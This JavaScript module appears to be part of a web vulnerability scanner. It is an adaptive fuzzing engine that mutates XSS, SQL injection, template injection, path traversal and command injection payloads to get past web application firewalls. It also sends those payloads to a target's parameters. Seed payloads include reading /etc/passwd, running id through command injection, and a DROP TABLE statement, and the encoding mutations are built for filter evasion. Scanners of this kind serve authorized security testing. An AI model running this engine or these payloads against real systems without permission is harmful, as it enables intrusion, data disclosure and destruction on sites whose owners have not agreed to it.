/**
 * Smart Payload Mutation Engine
 * Adaptive fuzzing that learns from server responses, WAF behavior,
 * and encoding patterns to generate mutated payloads that bypass filters.
 * Uses genetic algorithm-inspired mutation with fitness scoring.
 */

const { fetchPage, makeResult, logRequest } = require('./utils');

// Mutation strategies
const MUTATIONS = {
    // Case mutations
    caseSwap: (p) => p.split('').map(c => Math.random() > 0.5 ? c.toUpperCase() : c.toLowerCase()).join(''),
    randomCase: (p) => p.replace(/[a-z]/gi, c => Math.random() > 0.5 ? c.toUpperCase() : c.toLowerCase()),

    // Encoding mutations
    urlEncode: (p) => p.split('').map(c => '%' + c.charCodeAt(0).toString(16).padStart(2, '0')).join(''),
    doubleUrlEncode: (p) => p.split('').map(c => '%25' + c.charCodeAt(0).toString(16).padStart(2, '0')).join(''),
    htmlEncode: (p) => p.replace(/[<>"'&]/g, c => `&#${c.charCodeAt(0)};`),
    htmlHexEncode: (p) => p.replace(/[<>"'&]/g, c => `&#x${c.charCodeAt(0).toString(16)};`),
    unicodeEscape: (p) => p.split('').map(c => `\\u${c.charCodeAt(0).toString(16).padStart(4, '0')}`).join(''),
    utf8Overlong: (p) => p.replace(/</g, '%c0%bc').replace(/>/g, '%c0%be'),

    // Whitespace & comment mutations
    sqlComment: (p) => p.replace(/ /g, '/**/'),
    tabReplace: (p) => p.replace(/ /g, '\t'),
    newlineReplace: (p) => p.replace(/ /g, '\n'),
    nullByte: (p) => p + '%00',
    nullByteMiddle: (p) => { const mid = Math.floor(p.length / 2); return p.slice(0, mid) + '%00' + p.slice(mid); },

    // Tag mutations (XSS)
    tagCase: (p) => p.replace(/<(\/?)(script|img|svg|body|iframe)/gi, (m, s, t) =>
        '<' + s + t.split('').map(c => Math.random() > 0.5 ? c.toUpperCase() : c.toLowerCase()).join('')),
    extraSpaces: (p) => p.replace(/<(\w+)/g, '<$1 '),
    slashTag: (p) => p.replace(/<(\w+)/g, '</$1'),
    tagSplit: (p) => p.replace(/script/gi, 'scr\x00ipt'),

    // SQL mutations
    sqlCaseSwap: (p) => p.replace(/\b(SELECT|UNION|OR|AND|FROM|WHERE|INSERT|UPDATE|DELETE|DROP|NULL|SLEEP|WAITFOR)\b/gi,
        w => w.split('').map(c => Math.random() > 0.5 ? c.toUpperCase() : c.toLowerCase()).join('')),
    sqlInlineComment: (p) => p.replace(/\b(UNION|SELECT|OR|AND)\b/gi, '/*!$1*/'),
    sqlVersionComment: (p) => p.replace(/\b(UNION|SELECT)\b/gi, '/*!50000$1*/'),
    sqlLineComment: (p) => p.replace(/ /g, '--\n'),
    sqlParenPad: (p) => p.replace(/=/g, ' LIKE '),
    sqlConcatBypass: (p) => p.replace(/'(\w+)'/g, (_, w) => `CHAR(${[...w].map(c => c.charCodeAt(0)).join(',')})`),

    // Path traversal mutations
    dotSlashDouble: (p) => p.replace(/\.\.\//g, '....//'),
    dotSlashEncoded: (p) => p.replace(/\.\.\//g, '%2e%2e%2f'),
    dotSlashUnicode: (p) => p.replace(/\.\.\//g, '..%c0%af'),
    dotSlashBackslash: (p) => p.replace(/\.\.\//g, '..\\'),

    // Generic evasion
    addJunk: (p) => p + '&_=' + Math.random().toString(36).slice(2),
    reverseAndFlip: (p) => p.split('').reverse().join(''),
    base64Wrap: (p) => Buffer.from(p).toString('base64'),
    hexWrap: (p) => p.split('').map(c => '\\x' + c.charCodeAt(0).toString(16)).join(''),
};

// Fitness function — scores how well a mutated payload performed
function scoreFitness(response, marker, originalPayload) {
    let score = 0;
    const body = typeof response.data === 'string' ? response.data : '';

    // Full reflection (best case)
    if (body.includes(originalPayload)) score += 100;

    // Marker reflected
    if (marker && body.includes(marker)) score += 50;

    // Server error (might indicate processing)
    if (response.status >= 500) score += 30;

    // Different response length from baseline
    score += Math.min(20, Math.abs(body.length % 100));

    // Headers suggesting no WAF block
    const wafHeaders = ['x-waf', 'x-sucuri', 'x-cdn', 'cf-ray', 'x-firewall'];
    const blocked = wafHeaders.some(h => response.headers?.[h]);
    if (!blocked && response.status !== 403 && response.status !== 406) score += 15;

    // Time anomaly (might indicate processing)
    if (response._elapsed > 3000) score += 25;

    return score;
}

// Genetic-style selection: pick mutations based on fitness
function selectMutations(fitnessHistory, mutationNames, count = 3) {
    if (fitnessHistory.length === 0) {
        // Random selection for first generation
        const shuffled = [...mutationNames].sort(() => Math.random() - 0.5);
        return shuffled.slice(0, count);
    }

    // Weighted selection based on past fitness
    const weights = {};
    for (const entry of fitnessHistory) {
        for (const mut of entry.mutations) {
            if (!weights[mut]) weights[mut] = { total: 0, count: 0 };
            weights[mut].total += entry.fitness;
            weights[mut].count++;
        }
    }

    const scored = mutationNames.map(name => ({
        name,
        avgFitness: weights[name] ? weights[name].total / weights[name].count : 50 // Unknown = neutral
    }));

    scored.sort((a, b) => b.avgFitness - a.avgFitness);

    // Top performers + some exploration
    const elite = scored.slice(0, Math.ceil(count * 0.6)).map(s => s.name);
    const explore = scored.slice(Math.ceil(count * 0.6)).sort(() => Math.random() - 0.5).slice(0, count - elite.length).map(s => s.name);

    return [...elite, ...explore];
}

// Apply a chain of mutations to a payload
function mutatePayload(payload, mutationNames) {
    let result = payload;
    for (const name of mutationNames) {
        try {
            if (MUTATIONS[name]) result = MUTATIONS[name](result);
        } catch { }
    }
    return result;
}

// Determine which mutation category to use based on payload type
function getMutationCategory(payloadType) {
    switch (payloadType) {
        case 'xss': return ['caseSwap', 'urlEncode', 'htmlEncode', 'htmlHexEncode', 'tagCase', 'extraSpaces', 'nullByte', 'doubleUrlEncode', 'unicodeEscape'];
        case 'sqli': return ['sqlComment', 'sqlCaseSwap', 'sqlInlineComment', 'sqlVersionComment', 'sqlLineComment', 'sqlParenPad', 'sqlConcatBypass', 'urlEncode', 'doubleUrlEncode', 'tabReplace'];
        case 'ssti': return ['urlEncode', 'doubleUrlEncode', 'htmlEncode', 'unicodeEscape', 'utf8Overlong', 'nullByte', 'caseSwap'];
        case 'path': return ['dotSlashDouble', 'dotSlashEncoded', 'dotSlashUnicode', 'dotSlashBackslash', 'urlEncode', 'doubleUrlEncode', 'nullByte', 'utf8Overlong'];
        case 'cmdi': return ['urlEncode', 'doubleUrlEncode', 'tabReplace', 'newlineReplace', 'nullByte', 'nullByteMiddle', 'hexWrap', 'caseSwap'];
        default: return ['urlEncode', 'doubleUrlEncode', 'htmlEncode', 'caseSwap', 'nullByte', 'addJunk'];
    }
}

// Seed payloads for each category
const SEED_PAYLOADS = {
    xss: [
        { p: `<script>alert(1)</script>`, marker: 'alert(1)' },
        { p: `<img src=x onerror=alert(1)>`, marker: 'onerror' },
        { p: `<svg onload=alert(1)>`, marker: 'onload' },
        { p: `"><svg/onload=alert(1)>`, marker: 'onload' },
        { p: `javascript:alert(1)`, marker: 'javascript' },
        { p: `<iframe src="javascript:alert(1)">`, marker: 'javascript' },
        { p: `<details open ontoggle=alert(1)>`, marker: 'ontoggle' },
        { p: `'-alert(1)-'`, marker: 'alert' },
    ],
    sqli: [
        { p: `' OR 1=1--`, marker: null },
        { p: `' UNION SELECT NULL--`, marker: null },
        { p: `' AND SLEEP(5)--`, marker: null },
        { p: `1; DROP TABLE--`, marker: null },
        { p: `' OR '1'='1' /*`, marker: null },
        { p: `admin'--`, marker: null },
    ],
    ssti: [
        { p: `{{7*7}}`, marker: '49' },
        { p: `${'{'}${'{'}7*7${'}'} ${'}'}`, marker: '49' },
        { p: `<%= 7*7 %>`, marker: '49' },
        { p: `#{7*7}`, marker: '49' },
        { p: `{7*7}`, marker: '49' },
        { p: `{{constructor.constructor('return 1')()}}`, marker: null },
    ],
    path: [
        { p: `../../../etc/passwd`, marker: 'root:' },
        { p: `....//....//etc/passwd`, marker: 'root:' },
        { p: `..\\..\\..\\windows\\win.ini`, marker: '[extensions]' },
        { p: `/etc/passwd`, marker: 'root:' },
    ],
    cmdi: [
        { p: `; id`, marker: 'uid=' },
        { p: `| id`, marker: 'uid=' },
        { p: `$(id)`, marker: 'uid=' },
        { p: '`id`', marker: 'uid=' },
        { p: `; whoami`, marker: null },
        { p: `| cat /etc/passwd`, marker: 'root:' },
    ]
};

const GENERATIONS = 4;
const POPULATION_SIZE = 5;
const MAX_REQUESTS_PER_PARAM = 30;

/**
 * Run adaptive mutation fuzzing on a single parameter
 */
async function fuzzParameter(targetUrl, paramName, payloadType, crawlData) {
    const results = [];
    const requestLog = [];
    const seeds = SEED_PAYLOADS[payloadType] || SEED_PAYLOADS.xss;
    const mutationPool = getMutationCategory(payloadType);
    const fitnessHistory = [];
    let requestCount = 0;

    for (const seed of seeds) {
        if (requestCount >= MAX_REQUESTS_PER_PARAM) break;

        for (let gen = 0; gen < GENERATIONS; gen++) {
            if (requestCount >= MAX_REQUESTS_PER_PARAM) break;

            const selectedMuts = selectMutations(fitnessHistory, mutationPool, Math.min(3, 1 + gen));

            for (let pop = 0; pop < POPULATION_SIZE; pop++) {
                if (requestCount >= MAX_REQUESTS_PER_PARAM) break;

                // Apply random subset of selected mutations
                const mutsToApply = selectedMuts.filter(() => Math.random() > 0.3);
                if (mutsToApply.length === 0) mutsToApply.push(selectedMuts[0]);

                const mutated = mutatePayload(seed.p, mutsToApply);
                if (mutated === seed.p && gen > 0) continue; // Skip if no actual mutation

                try {
                    const testUrl = new URL(targetUrl);
                    testUrl.searchParams.set(paramName, mutated);

                    const res = await fetchPage(testUrl.toString(), { timeout: 8000 });
                    requestCount++;

                    const fitness = scoreFitness(res, seed.marker, mutated);
                    fitnessHistory.push({ mutations: mutsToApply, fitness, generation: gen });

                    requestLog.push(logRequest('GET', testUrl.toString(), res.status, res._elapsed, `mutate:${payloadType}:gen${gen}`));

                    const body = typeof res.data === 'string' ? res.data : '';

                    // Check for successful injection
                    if (body.includes(mutated)) {
                        results.push(makeResult('payload-mutator',
                            `🧬 WAF Bypass: ${payloadType.toUpperCase()} via mutated payload [${paramName}]`,
                            payloadType === 'sqli' || payloadType === 'cmdi' ? 'critical' : 'high',
                            `Mutated payload bypassed filters on parameter "${paramName}".\n` +
                            `Original: ${seed.p}\nMutated: ${mutated}\nMutations: ${mutsToApply.join(' → ')}\nGeneration: ${gen + 1}`,
                            { parameter: paramName, original: seed.p, mutated, mutations: mutsToApply, generation: gen + 1, fitness, type: payloadType }
                        ));
                    } else if (seed.marker && body.includes(seed.marker)) {
                        results.push(makeResult('payload-mutator',
                            `🧬 Partial Bypass: ${payloadType.toUpperCase()} marker reflected [${paramName}]`,
                            'medium',
                            `Mutation achieved partial filter bypass — marker "${seed.marker}" reflected.\n` +
                            `Mutations: ${mutsToApply.join(' → ')}\nGeneration: ${gen + 1}`,
                            { parameter: paramName, marker: seed.marker, mutations: mutsToApply, generation: gen + 1, fitness, type: payloadType }
                        ));
                    }

                    // Time-based detection for SQLi/CMDi
                    if ((payloadType === 'sqli' || payloadType === 'cmdi') && res._elapsed > 4500) {
                        results.push(makeResult('payload-mutator',
                            `🧬 Time-Based Detection: ${payloadType.toUpperCase()} [${paramName}]`,
                            'high',
                            `Mutated payload caused ${res._elapsed}ms delay (possible blind injection).\n` +
                            `Payload: ${mutated}\nMutations: ${mutsToApply.join(' → ')}`,
                            { parameter: paramName, elapsed: res._elapsed, mutations: mutsToApply, type: payloadType }
                        ));
                    }

                } catch { requestCount++; }
            }
        }
    }

    // Evolution summary
    if (fitnessHistory.length > 0) {
        const avgFitness = fitnessHistory.reduce((a, b) => a + b.fitness, 0) / fitnessHistory.length;
        const maxFitness = Math.max(...fitnessHistory.map(f => f.fitness));
        const bestMutations = {};
        for (const entry of fitnessHistory) {
            for (const mut of entry.mutations) {
                if (!bestMutations[mut]) bestMutations[mut] = { total: 0, count: 0 };
                bestMutations[mut].total += entry.fitness;
                bestMutations[mut].count++;
            }
        }
        const topMutations = Object.entries(bestMutations)
            .map(([name, stats]) => ({ name, avg: stats.total / stats.count }))
            .sort((a, b) => b.avg - a.avg)
            .slice(0, 5);

        results.push(makeResult('payload-mutator',
            `📈 Mutation Evolution Report [${paramName}:${payloadType}]`,
            'info',
            `Generations: ${GENERATIONS} | Population: ${POPULATION_SIZE} | Requests: ${requestCount}\n` +
            `Avg fitness: ${avgFitness.toFixed(1)} | Peak: ${maxFitness}\n` +
            `Top mutations: ${topMutations.map(m => `${m.name}(${m.avg.toFixed(0)})`).join(', ')}`,
            { type: 'evolution_report', avgFitness, maxFitness, topMutations, requestCount, payloadType }
        ));
    }

    results._requestLog = requestLog;
    return results;
}

/**
 * Main smart mutation scanner
 */
async function scanMutations(targetUrl, crawlData) {
    const results = [];
    results._requestLog = [];

    const parsed = new URL(targetUrl);
    const urlParams = [...parsed.searchParams.keys()];
    const testParams = [];

    // Collect params from URL
    for (const key of urlParams) testParams.push(key);

    // Collect from crawl data
    if (crawlData && crawlData.params) {
        for (const p of crawlData.params) {
            if (!testParams.includes(p)) testParams.push(p);
        }
    }

    if (testParams.length === 0) {
        results.push(makeResult('payload-mutator', 'No parameters for mutation testing', 'info',
            'No URL params or discovered parameters. Add ?param=value to enable adaptive fuzzing.'));
        return results;
    }

    // Determine which payload types to test based on heuristics
    const payloadTypes = ['xss', 'sqli'];
    if (crawlData && crawlData.forms?.length > 0) payloadTypes.push('ssti');

    for (const param of testParams.slice(0, 5)) {
        for (const pType of payloadTypes) {
            try {
                const paramResults = await fuzzParameter(targetUrl, param, pType, crawlData);
                const findings = paramResults.filter(r => r.severity !== 'info');
                results.push(...paramResults);
                if (paramResults._requestLog) results._requestLog.push(...paramResults._requestLog);

                // If we found a bypass, don't test more types on this param (efficiency)
                if (findings.some(f => f.severity === 'critical' || f.severity === 'high')) break;
            } catch { }
        }
    }

    if (results.filter(r => r.severity !== 'info').length === 0) {
        results.push(makeResult('payload-mutator', 'No WAF bypasses found', 'info',
            `Tested ${testParams.length} params with ${payloadTypes.length} payload types across ${GENERATIONS} mutation generations.`));
    }

    return results;
}

module.exports = { scanMutations, fuzzParameter, mutatePayload, MUTATIONS };
